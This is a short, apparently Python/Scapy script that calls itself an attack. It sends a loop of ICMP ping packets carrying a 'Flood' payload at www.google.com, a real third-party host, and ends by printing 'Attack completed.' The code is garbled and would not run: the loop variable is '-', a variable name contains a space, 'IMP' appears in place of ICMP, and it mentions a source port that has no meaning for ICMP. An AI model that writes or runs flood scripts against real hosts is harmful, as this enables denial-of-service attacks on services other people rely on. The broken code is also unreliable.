# Target
target = "www.google.com"
num_packets = 15 # Number of packets to send
print(f"Sending {num_packets} IMP packets to {target} with source port 80.")

for - in range(num_ packets) :
    packet = IP(dst=target) / IMP() / Raw(b"Flood") # ICMP Ping Packet
    send (packet, verbose=False)

print("Attack completed.")